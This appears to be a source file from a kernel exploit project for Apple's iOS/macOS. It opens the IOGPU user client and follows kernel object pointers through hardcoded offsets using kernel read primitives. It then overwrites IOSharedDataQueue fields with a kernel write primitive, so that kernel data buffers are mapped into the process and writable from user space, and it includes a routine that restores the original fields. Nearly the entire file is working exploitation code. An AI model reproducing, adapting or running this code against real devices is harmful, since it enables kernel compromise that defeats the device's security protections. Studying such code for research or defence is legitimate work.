//
//  IOGPU.m
//  darksword-kexploit-fun
//
//  Created by seo on 12/2/26.
//

#include <sys/socket.h>
#include <pthread.h>
#include <stdatomic.h>
#include <sys/param.h>
#include <unistd.h>
#include <string.h>

#include "IOGPU.h"
#include "../iokit.h"
#include "../kexploit/kutils.h"
#include "../kexploit/krw.h"
#include "../kexploit/kexploit_opa334.h"
#include "../kexploit/offsets.h"

struct WeirdTrickContext gWeirdTrickContext = { 0 };

// ref: https://github.com/potmdehex/multicast_bytecopy/blob/main/multicast_bytecopy/exploit/IOGPU.c#L5
io_connect_t IOGPU_init(void)
{
    mach_port_t mp = MACH_PORT_NULL;
    kern_return_t IOMasterPort(mach_port_t, mach_port_t *);
    IOMasterPort(MACH_PORT_NULL, &mp);
    io_connect_t uc;

    io_service_t s = IOServiceGetMatchingService(mp, IOServiceMatching("IOGPU"));
    if (s == MACH_PORT_NULL)
    {
        return 0;
    }
    
    // ref: IOGPUDeviceUserClient::init
    if (IOServiceOpen(s, mach_task_self(), 1, &uc) != KERN_SUCCESS)
    {
        return 0;
    }
    
    return uc;
}

void IOGPU_exit(io_connect_t uc)
{
    IOServiceClose(uc);
}

int IOGPU_create_notification_queue(io_connect_t uc, uint64_t num_entries, uint64_t entry_sz, struct IOGPU_create_notificationqueue_output *output) {
    struct IOGPU_create_notification_queue_input scalar = {
        .num_entries = num_entries,
        .entry_size = entry_sz,
    };
    size_t out_size = sizeof(*output);
    kern_return_t kr = IOConnectCallMethod(uc,
                                           IOGPU_SELECTOR_CREATE_NOTIFICATION_QUEUE,
                                           (const uint64_t *)&scalar,
                                           sizeof(scalar) / sizeof(uint64_t),
                                           0, 0, 0, 0,
                                           output, &out_size);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] failed to create notification queue (%s)\n", __FUNCTION__, __LINE__, mach_error_string(kr));
        return -1;
    }
    if (out_size != sizeof(*output) || !output->address) {
        printf("[%s:%d] bad notification queue output (out_size: %zu, address: 0x%llx)\n", __FUNCTION__, __LINE__, out_size, output->address);
        return -1;
    }
    return 0;
}

int kmem_alloc_data_via_iogpu_nq(void) {
    io_connect_t iogpu_connect = IOGPU_init();
    
    // old: nq_table, new: IOGPUObjects
    // iogpu_connect -> IOGPUDeviceUserClient -> IOGPUDevice -> IOGPUNamespace(nq) -> IOGPUObject*[]
    uint64_t iogpu_connect_kobj = task_get_ipc_port_kobject(task_self(), iogpu_connect);
    uint64_t IOGPUDeviceUserClient_kobj = kread_ptr(iogpu_connect_kobj + off_iomachport_object);
    uint64_t IOGPUDevice_kobj = kread_ptr(IOGPUDeviceUserClient_kobj + off_IOGPUDeviceUserClient_IOGPUDevice);
    if (!IOGPUDevice_kobj) {
        printf("[%s:%d] Obtaining IOGPUDevice_kobj failed ...\n", __FUNCTION__, __LINE__);
        return -1;
    }
    uint64_t IOGPUNamespace_kobj = kread64(IOGPUDevice_kobj + off_IOGPUDevice_IOGPUNamespace_nq);
    uint64_t IOGPUNamespace_handles = kread64(IOGPUNamespace_kobj + off_IOGPUNamespace_handles);
    
    gWeirdTrickContext.kaddr = calloc(IOGPU_KSTACK_COUNT, sizeof(uint64_t));
    gWeirdTrickContext.uaddr = calloc(IOGPU_KSTACK_COUNT, sizeof(void *));
    gWeirdTrickContext.saved = calloc(IOGPU_KSTACK_COUNT, sizeof(struct IOSharedDataQueueSavedHead));
    gWeirdTrickContext.saved_count = 0;
#define IOGPU_KSTACK_ALLOC_SIZE                     (0xC000)
    for (uint32_t i = 0; i < IOGPU_KSTACK_COUNT; i++) {
        // old: kstack_make_pair ...
        // ref: kernel::utils::apiv2::KmemAllocMultiple @ 0x5A4444
        
        struct IOGPU_create_notificationqueue_output output = { 0 };
        if(IOGPU_create_notification_queue(iogpu_connect, (IOGPU_KSTACK_ALLOC_SIZE >> 5) - 1, 28, &output) != 0) {
            printf("[%s:%d] Failed to create notification queue\n", __FUNCTION__, __LINE__);
            return -1;
        }
        
        uint64_t IOGPUNotificationQueue_kobj = kread64(IOGPUNamespace_handles + 8 * output.id);
        uint64_t IOSharedDataQueue_kobj = kread64(IOGPUNotificationQueue_kobj + off_IOGPUNotificationQueue_IOSharedDataQueue);
        uint64_t kmem_data_kaddr = kread64(IOSharedDataQueue_kobj + off_IODataQueue_dataQueue);
        
        int prot = VM_PROT_READ | VM_PROT_WRITE;
        int max_prot = prot;
        vm_address_t target = 0;
        kern_return_t kr = vm_remap(
            mach_task_self(),
            &target,
            IOGPU_KSTACK_ALLOC_SIZE,
            0,
            VM_FLAGS_ANYWHERE,
            mach_task_self(),
            output.address,
            0,
            &prot,
            &max_prot,
            VM_INHERIT_NONE
        );
        if (kr != KERN_SUCCESS || !target) {
            return -1;
        }
        
        uint8_t IOSharedDataQueue_head[32];
        kreadbuf(IOSharedDataQueue_kobj, IOSharedDataQueue_head, sizeof(IOSharedDataQueue_head));
        /*
         io_connect_t (IOGPUDeviceUserClient port)
           → IOGPUDeviceUserClient
           → IOGPUDevice                            +0x90  (IOGPUNamespace* nq)
           → IOGPUNamespace                         +0x10  (handles[])
           → IOGPUNotificationQueue  = handles[id]
           → IOSharedDataQueue                      +0x10
                ├─ +0x10  IODataQueue::dataQueue   (IODataQueueMemory*)  ← make 0
                ├─ +0x18  IODataQueue::notifyMsg   (void*, 32B kalloc)   ← make 0
                └─ +0x20  IOSharedDataQueue::_reserved (ExpansionData*)  ← keep
         
         (lldb) type lookup IOSharedDataQueue
         class IOSharedDataQueue : public IODataQueue {
         ...
         (lldb) p/x offsetof(IODataQueue, dataQueue)
         (unsigned long) 0x0000000000000010
         (lldb) p/x offsetof(IODataQueue, notifyMsg)
         (unsigned long) 0x0000000000000018
         */
        
        // save IOSharedDataQueue_head kdata for restoring in future
        // will be used by `kmem_alloc_data_via_iogpu_nq_restore` func
        struct IOSharedDataQueueSavedHead *saved = &gWeirdTrickContext.saved[i];
        saved->IOSharedDataQueue_kobj = IOSharedDataQueue_kobj;
        memcpy(saved->head, IOSharedDataQueue_head, sizeof(saved->head));

        memset(IOSharedDataQueue_head + off_IODataQueue_dataQueue, 0, 2 * sizeof(uint64_t));
        early_kwrite32bytes(IOSharedDataQueue_kobj, IOSharedDataQueue_head);    // 32bytes => kread64 * 4
        gWeirdTrickContext.saved_count = i + 1;
        
        gWeirdTrickContext.kaddr[i] = kmem_data_kaddr;
        gWeirdTrickContext.uaddr[i] = target;
        
//        printf("[%s:%d] i=%u kaddr=0x%llx uaddr=0x%llx\n", __FUNCTION__, __LINE__, i, gWeirdTrickContext.kaddr[i], gWeirdTrickContext.uaddr[i]);
    }
    
    if(!gWeirdTrickContext.saved_count) {
        free(gWeirdTrickContext.kaddr);
        gWeirdTrickContext.kaddr = NULL;
        
        free(gWeirdTrickContext.uaddr);
        gWeirdTrickContext.uaddr = NULL;
        
        IOGPU_exit(iogpu_connect);
        return -1;
    }
    
    
    return 0;
}

int kmem_alloc_data_via_iogpu_nq_restore(void) {
    if (!gWeirdTrickContext.saved) return -1;

    for (uint32_t i = 0; i < gWeirdTrickContext.saved_count; i++) {
        struct IOSharedDataQueueSavedHead *saved = &gWeirdTrickContext.saved[i];
        if (!saved->IOSharedDataQueue_kobj) continue;
        if (saved->seeded) continue;

        early_kwrite32bytes(saved->IOSharedDataQueue_kobj, saved->head);
        saved->IOSharedDataQueue_kobj = 0;
    }

    free(gWeirdTrickContext.saved);
    gWeirdTrickContext.saved = NULL;
    gWeirdTrickContext.saved_count = 0;
    
    return 0;
}
